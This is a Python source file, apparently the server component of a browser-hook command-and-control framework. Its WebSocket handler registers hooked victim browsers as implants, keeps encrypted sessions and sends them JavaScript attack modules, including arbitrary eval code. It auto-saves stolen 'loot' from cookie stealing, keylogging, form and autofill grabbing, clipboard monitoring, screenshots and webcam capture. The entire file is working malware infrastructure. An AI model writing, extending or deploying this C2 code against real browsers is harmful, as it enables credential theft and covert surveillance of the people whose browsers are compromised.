"""WebSocket handler for browser hook connections.

Manages the real-time C2 <-> hook communication channel.  The first message
from a hook is an unencrypted ``checkin``; all subsequent messages are
AES-256-GCM encrypted with the per-session key established during checkin.
"""

from __future__ import annotations

import base64
import json
import logging
from pathlib import Path

from fastapi import WebSocket, WebSocketDisconnect

from server.config import get_settings
from server.core.crypto import encrypt, decrypt, compute_resume_token, verify_resume_token
from server.core.session_manager import SessionManager
from server.core.task_queue import TaskQueue
from sqlalchemy import select

from server.models import AsyncSessionLocal
from server.models.loot import Loot
from server.models.task import Task

MODULES_DIR = Path(__file__).resolve().parent.parent.parent / "modules"

logger = logging.getLogger(__name__)


class WSHandler:
    """Manages WebSocket connections from browser hooks (implants)."""

    def __init__(self) -> None:
        self.session_manager = SessionManager()
        self.task_queue = TaskQueue()
        # session_id -> active WebSocket (hooks)
        self.connections: dict[str, WebSocket] = {}
        # session_id -> AES-256 key (raw bytes)
        self.session_keys: dict[str, bytes] = {}
        # session_id -> outbound sequence counter
        self.seq_out: dict[str, int] = {}
        # session_id -> expected inbound sequence counter
        self.seq_in: dict[str, int] = {}
        # panel_id -> active WebSocket (operator panels)
        self.panel_connections: dict[str, WebSocket] = {}

    # ------------------------------------------------------------------
    # Main connection loop
    # ------------------------------------------------------------------

    async def _receive_any(self, ws: WebSocket) -> str:
        """Receive a WebSocket message as text, regardless of frame type."""
        msg = await ws.receive()
        if msg.get("text") is not None:
            return msg["text"]
        if msg.get("bytes") is not None:
            return msg["bytes"].decode("utf-8", errors="replace")
        raise WebSocketDisconnect()

    async def handle_connection_from_checkin(self, ws: WebSocket, first_msg: dict) -> None:
        """Handle a hook whose first (checkin) message was already read by the caller."""
        session_id: str | None = None
        try:
            session_id = await self.handle_checkin(ws, first_msg)
            logger.info("Hook checked in (pre-parsed): session=%s", session_id)
            await self._message_loop(ws, session_id)
        except WebSocketDisconnect:
            logger.info("Hook disconnected: session=%s", session_id)
        except Exception:
            logger.exception("Error handling connection for session=%s", session_id)
        finally:
            if session_id:
                self.connections.pop(session_id, None)
                self.session_keys.pop(session_id, None)
                self.seq_out.pop(session_id, None)
                self.seq_in.pop(session_id, None)
                try:
                    async with AsyncSessionLocal() as db:
                        await self.task_queue.reset_inflight(db, session_id)
                except Exception:
                    logger.warning("Failed to reset inflight tasks for session %s", session_id)

    async def handle_connection(self, ws: WebSocket) -> None:
        """Accept a hook connection, authenticate via checkin, then loop."""
        await ws.accept()
        session_id: str | None = None

        try:
            raw_first = await self._receive_any(ws)
            first_msg = json.loads(raw_first)

            if first_msg.get("type") != "checkin":
                await ws.close(code=4001, reason="First message must be checkin")
                return

            session_id = await self.handle_checkin(ws, first_msg)
            logger.info("Hook checked in: session=%s", session_id)
            await self._message_loop(ws, session_id)

        except WebSocketDisconnect:
            logger.info("Hook disconnected: session=%s", session_id)
        except Exception:
            logger.exception("Error handling connection for session=%s", session_id)
        finally:
            if session_id:
                self.connections.pop(session_id, None)
                self.session_keys.pop(session_id, None)
                self.seq_out.pop(session_id, None)
                self.seq_in.pop(session_id, None)
                try:
                    async with AsyncSessionLocal() as db:
                        await self.task_queue.reset_inflight(db, session_id)
                except Exception:
                    logger.warning("Failed to reset inflight tasks for session %s", session_id)

    async def _message_loop(self, ws: WebSocket, session_id: str) -> None:
        """Process encrypted messages from a hook in a loop."""
        while True:
            raw = await self._receive_any(ws)
            try:
                data = self._decrypt_message(session_id, raw)
            except Exception:
                logger.warning("Failed to decrypt message from session %s, skipping", session_id)
                continue

            msg_type = data.get("type")

            try:
                if msg_type == "result":
                    await self.handle_result(ws, session_id, data)
                elif msg_type == "loot":
                    await self.handle_loot(ws, session_id, data)
                elif msg_type == "heartbeat":
                    await self.handle_heartbeat(ws, session_id, data)
                else:
                    logger.warning(
                        "Unknown message type '%s' from session %s",
                        msg_type,
                        session_id,
                    )
            except Exception:
                logger.exception(
                    "Error handling '%s' from session %s (connection kept alive)",
                    msg_type,
                    session_id,
                )

    # ------------------------------------------------------------------
    # Message handlers
    # ------------------------------------------------------------------

    async def handle_checkin(self, ws: WebSocket, data: dict) -> str:
        """Register a new session or resume an existing one."""
        settings = get_settings()
        is_tls = ws.url.scheme == "wss" or ws.headers.get("x-forwarded-proto") == "https"
        if settings.REQUIRE_TLS and not is_tls:
            logger.warning("Rejecting non-TLS hook connection (REQUIRE_TLS=true)")
            await ws.close(code=4003, reason="TLS required")
            raise WebSocketDisconnect()
        if not is_tls:
            logger.warning("Hook connecting without TLS — session key transmitted in plaintext")

        inner = data.get("data", {})
        fingerprint = inner.get("fingerprint", data.get("fingerprint", {}))
        ip = ws.client.host if ws.client else data.get("ip", "unknown")
        user_agent = data.get("user_agent") or ws.headers.get("user-agent", "unknown")
        vector = data.get("vector", "unknown")

        resume_sid = data.get("session_id")
        resume_token = data.get("resume_token")

        if resume_sid:
            if not resume_token:
                logger.warning("Session resume rejected (no resume_token): %s", resume_sid)
                await ws.close(code=4003, reason="Resume token required")
                return resume_sid

            async with AsyncSessionLocal() as db:
                existing = await self.session_manager.get_session(db, resume_sid)

            if existing and existing.get("metadata_", {}).get("session_key"):
                key_b64 = existing["metadata_"]["session_key"]
                session_key = base64.b64decode(key_b64)

                if not verify_resume_token(resume_sid, session_key, resume_token):
                    logger.warning("Session resume rejected (invalid token): %s", resume_sid)
                    await ws.close(code=4003, reason="Invalid resume token")
                    return resume_sid

                self.connections[resume_sid] = ws
                self.session_keys[resume_sid] = session_key
                self.seq_out[resume_sid] = 0
                self.seq_in[resume_sid] = 0

                async with AsyncSessionLocal() as db:
                    await self.session_manager.heartbeat(db, resume_sid)

                new_resume_token = compute_resume_token(resume_sid, session_key)
                config_response = {
                    "type": "config",
                    "sid": resume_sid,
                    "key": key_b64,
                    "resume_token": new_resume_token,
                    "status": "resumed",
                    "config": {"sid": resume_sid},
                }
                await ws.send_text(json.dumps(config_response))

                await self._notify_panels({
                    "type": "session_update",
                    "session_id": resume_sid,
                })

                async with AsyncSessionLocal() as db:
                    pending = await self.task_queue.get_pending(db, resume_sid)
                for task in pending:
                    await self.send_task(resume_sid, task)

                logger.info("Session %s resumed via reconnect", resume_sid)
                return resume_sid

        async with AsyncSessionLocal() as db:
            reg = await self.session_manager.register(
                db,
                fingerprint=fingerprint,
                ip=ip,
                user_agent=user_agent,
                vector=vector,
            )

        session_id = reg["session_id"]
        key_b64 = reg["session_key"]
        session_key = base64.b64decode(key_b64)

        self.connections[session_id] = ws
        self.session_keys[session_id] = session_key
        self.seq_out[session_id] = 0
        self.seq_in[session_id] = 0

        config_response = {
            "type": "config",
            "sid": session_id,
            "key": key_b64,
            "resume_token": reg["resume_token"],
            "status": "registered",
            "config": {"sid": session_id},
        }
        await ws.send_text(json.dumps(config_response))

        await self._notify_panels({
            "type": "session_new",
            "session_id": session_id,
        })

        async with AsyncSessionLocal() as db:
            pending = await self.task_queue.get_pending(db, session_id)
        for task in pending:
            await self.send_task(session_id, task)

        return session_id

    _AUTO_LOOT_MAP = {
        "creds/cookie_steal": "credential",
        "creds/autofill_grab": "credential",
        "creds/form_grabber": "credential",
        "creds/keylogger": "credential",
        "creds/clipboard_monitor": "credential",
        "spy/screenshot": "recon",
        "spy/screencast": "recon",
        "spy/dom_watcher": "recon",
        "spy/input_mirror": "recon",
        "spy/request_intercept": "recon",
        "spy/tab_monitor": "recon",
        "recon/fingerprint": "recon",
        "recon/storage_dump": "credential",
        "recon/network_map": "recon",
    }

    async def handle_result(
        self, ws: WebSocket, session_id: str, data: dict
    ) -> None:
        """Store the result of a completed (or failed) task and auto-save loot."""
        task_id = data.get("tid", data.get("task_id", ""))
        result = data.get("result", {})
        success = data.get("success", True)

        module_name = None
        async with AsyncSessionLocal() as db:
            if success:
                await self.task_queue.complete(db, task_id, result)
                logger.info("Task %s completed by session %s", task_id, session_id)
                stmt = select(Task).where(Task.id == task_id)
                row = await db.execute(stmt)
                task_obj = row.scalar_one_or_none()
                if task_obj:
                    module_name = task_obj.module_name
            else:
                error = data.get("error", str(result))
                await self.task_queue.fail(db, task_id, error)
                logger.warning(
                    "Task %s failed in session %s: %s", task_id, session_id, error
                )

        if success and module_name and result:
            loot_category = self._AUTO_LOOT_MAP.get(module_name)
            if not loot_category and "/" in module_name:
                prefix = module_name.split("/")[0]
                if prefix in ("creds",):
                    loot_category = "credential"
                elif prefix in ("spy", "recon"):
                    loot_category = "recon"
            if loot_category:
                async with AsyncSessionLocal() as db:
                    loot = Loot(
                        session_id=session_id,
                        category=loot_category,
                        data=result,
                        source=module_name,
                    )
                    db.add(loot)
                    await db.commit()
                logger.info(
                    "Auto-loot saved: category=%s source=%s session=%s",
                    loot_category, module_name, session_id,
                )
                await self._notify_panels({
                    "type": "loot_new",
                    "session_id": session_id,
                    "category": loot_category,
                })

                _IMAGE_MODULES = {
                    "spy/screenshot": "screenshots",
                    "spy/screencast": "screencasts",
                    "spy/webcam": "webcams",
                }
                if module_name in _IMAGE_MODULES and isinstance(result, dict) and result.get("image"):
                    await self._save_image_loot(session_id, result, _IMAGE_MODULES[module_name])

        await self._notify_panels({
            "type": "task_complete",
            "task_id": task_id,
            "session_id": session_id,
            "success": success,
        })

    async def handle_loot(
        self, ws: WebSocket, session_id: str, data: dict
    ) -> None:
        """Persist captured loot to the database."""
        category = data.get("category", "uncategorized")
        loot_data = data.get("data", {})
        source = data.get("source", "unknown")

        if isinstance(loot_data, dict) and "moduleId" in loot_data and "loot" in loot_data:
            task_id = loot_data["moduleId"]
            loot_data = loot_data["loot"]
            async with AsyncSessionLocal() as db:
                stmt = select(Task).where(Task.id == task_id)
                row = await db.execute(stmt)
                task_obj = row.scalar_one_or_none()
                if task_obj:
                    if source == "unknown":
                        source = task_obj.module_name
                    if category == "uncategorized":
                        category = self._AUTO_LOOT_MAP.get(
                            task_obj.module_name,
                            "credential" if task_obj.module_name.startswith("creds/") else
                            "recon" if task_obj.module_name.startswith(("spy/", "recon/")) else
                            "uncategorized"
                        )
                    if task_obj.status in ("sent", "pending"):
                        task_obj.status = "running"
                        await db.commit()
                        await self._notify_panels({
                            "type": "task_running",
                            "task_id": task_id,
                            "session_id": session_id,
                        })

        async with AsyncSessionLocal() as db:
            loot = Loot(
                session_id=session_id,
                category=category,
                data=loot_data,
                source=source,
            )
            db.add(loot)
            await db.commit()

        logger.info(
            "Loot captured: category=%s session=%s source=%s",
            category,
            session_id,
            source,
        )

        await self._notify_panels({
            "type": "loot_new",
            "session_id": session_id,
            "category": category,
        })

        _IMAGE_SOURCES = {"spy/screenshot", "spy/screencast", "spy/webcam"}
        if source in _IMAGE_SOURCES and isinstance(loot_data, dict) and loot_data.get("image"):
            folder = source.split("/")[1] + "s"
            await self._save_image_loot(session_id, loot_data, folder)

    async def _save_image_loot(self, session_id: str, result: dict, subfolder: str = "screenshots") -> None:
        """Save image loot (screenshot, screencast frame, webcam) to disk."""
        try:
            settings = get_settings()
            loot_dir = Path(settings.LOOT_DIR) / subfolder
            loot_dir.mkdir(parents=True, exist_ok=True)

            img_data = result.get("image") or result.get("screenshot") or result.get("data")
            if not img_data or not isinstance(img_data, str):
                return

            if "," in img_data:
                img_data = img_data.split(",", 1)[1]

            raw = base64.b64decode(img_data)
            from datetime import datetime, timezone
            ts = datetime.now(timezone.utc).strftime("%Y%m%d_%H%M%S")
            sid_short = session_id[:8] if session_id else "unknown"
            frame = result.get("frame")
            suffix = f"_f{frame}" if frame else ""
            ext = "jpg" if result.get("format") == "jpeg" else "png"
            filename = f"{ts}_{sid_short}{suffix}.{ext}"
            filepath = loot_dir / filename
            filepath.write_bytes(raw)
            logger.info("%s saved: %s (%d bytes)", subfolder.rstrip('s').title(), filepath, len(raw))
        except Exception:
            logger.warning("Failed to save %s for session %s", subfolder, session_id)

    async def handle_heartbeat(
        self, ws: WebSocket, session_id: str, data: dict
    ) -> None:
        """Update last_seen and push any pending tasks."""
        async with AsyncSessionLocal() as db:
            await self.session_manager.heartbeat(db, session_id)
            pending = await self.task_queue.get_pending(db, session_id)

        for task in pending:
            await self.send_task(session_id, task)

        logger.debug(
            "Heartbeat from session %s, pushed %d tasks", session_id, len(pending)
        )

    # ------------------------------------------------------------------
    # Outbound messaging
    # ------------------------------------------------------------------

    def _load_module_code(self, module_name: str) -> str | None:
        """Read module JS source from disk. module_name can be 'category/name' or just 'name'."""
        js_path = MODULES_DIR / f"{module_name}.js"
        if not js_path.resolve().is_relative_to(MODULES_DIR.resolve()):
            logger.warning("Path traversal attempt blocked in module load: %s", module_name)
            return None
        if js_path.exists():
            return js_path.read_text(encoding="utf-8")
        for p in MODULES_DIR.rglob(f"{module_name}.js"):
            return p.read_text(encoding="utf-8")
        return None

    async def send_task(self, session_id: str, task: dict) -> None:
        """Encrypt and send a task payload to the hook."""
        ws = self.connections.get(session_id)
        if ws is None:
            logger.warning(
                "Cannot send task to session %s: no active connection", session_id
            )
            return

        module_name = task.get("module_name", "")
        module_code = self._load_module_code(module_name)

        if module_name == "eval":
            raw_code = task.get("args", {}).get("code", "")
            module_code = f"async function(args, api) {{ return eval({json.dumps(raw_code)}); }}"

        if not module_code and module_name != "eval":
            logger.warning("Module code not found for '%s'", module_name)

        task_id = task.get("id", "")
        payload = {
            "type": "task",
            "tid": task_id,
            "module": {
                "id": module_name,
                "tid": task_id,
                "code": module_code or "",
                "args": task.get("args", {}),
            },
        }
        encrypted = self._encrypt_message(session_id, payload)
        await ws.send_text(encrypted)

        # Mark the task as sent
        task_id = task.get("id", "")
        if task_id:
            async with AsyncSessionLocal() as db:
                await self.task_queue.mark_sent(db, task_id)

        logger.debug("Task %s sent to session %s", payload["tid"], session_id)

    async def broadcast(self, message: dict) -> None:
        """Send an encrypted message to all connected hook WebSockets."""
        dead = []
        for sid, ws in self.connections.items():
            try:
                encrypted = self._encrypt_message(sid, message)
                await ws.send_text(encrypted)
            except Exception:
                dead.append(sid)
        for sid in dead:
            self.connections.pop(sid, None)
            self.session_keys.pop(sid, None)
            self.seq_out.pop(sid, None)
            self.seq_in.pop(sid, None)

    async def send_kill(self, session_id: str) -> None:
        """Send a kill command to the hook and tear down the connection."""
        ws = self.connections.get(session_id)
        if ws is None:
            logger.warning(
                "Cannot send kill to session %s: no active connection", session_id
            )
            return

        kill_payload = {"type": "kill"}
        try:
            encrypted = self._encrypt_message(session_id, kill_payload)
            await ws.send_text(encrypted)
        except Exception:
            logger.warning("Failed to send kill frame to session %s", session_id)
        finally:
            self.connections.pop(session_id, None)
            self.session_keys.pop(session_id, None)
            self.seq_out.pop(session_id, None)
            self.seq_in.pop(session_id, None)
            try:
                await ws.close()
            except Exception:
                pass

        logger.info("Kill sent to session %s", session_id)

    # ------------------------------------------------------------------
    # Panel notifications
    # ------------------------------------------------------------------

    async def _notify_panels(self, event: dict) -> None:
        """Send a JSON event to all connected operator panels."""
        raw = json.dumps(event)
        dead = []
        for pid, ws in self.panel_connections.items():
            try:
                await ws.send_text(raw)
            except Exception:
                dead.append(pid)
        for pid in dead:
            self.panel_connections.pop(pid, None)

    # ------------------------------------------------------------------
    # Encryption helpers
    # ------------------------------------------------------------------

    def _decrypt_message(self, session_id: str, raw: str) -> dict:
        """Decrypt an incoming encrypted message and return parsed JSON.

        The hook sends: base64(seq[4] + nonce[12] + ciphertext + tag[16])
        with seq as AES-GCM AAD.
        """
        key = self.session_keys.get(session_id)
        if key is None:
            raise ValueError(f"No session key for {session_id}")

        expected_seq = self.seq_in.get(session_id, 0)
        plaintext = decrypt(raw, key, expected_seq=expected_seq)

        raw_bytes = base64.b64decode(raw)
        actual_seq = int.from_bytes(raw_bytes[:4], "big")
        self.seq_in[session_id] = actual_seq + 1

        return json.loads(plaintext)

    def _encrypt_message(self, session_id: str, data: dict) -> str:
        """JSON-encode and encrypt a message for transmission.

        Matches the hook's expected format: base64(seq[4] + nonce[12] + ciphertext + tag[16])
        with seq as AES-GCM AAD.
        """
        key = self.session_keys.get(session_id)
        if key is None:
            raise ValueError(f"No session key for {session_id}")

        seq = self.seq_out.get(session_id, 0)
        self.seq_out[session_id] = seq + 1

        plaintext = json.dumps(data)
        return encrypt(plaintext, key, seq=seq)


# Module-level singleton used by API routes and main.py
ws_handler = WSHandler()
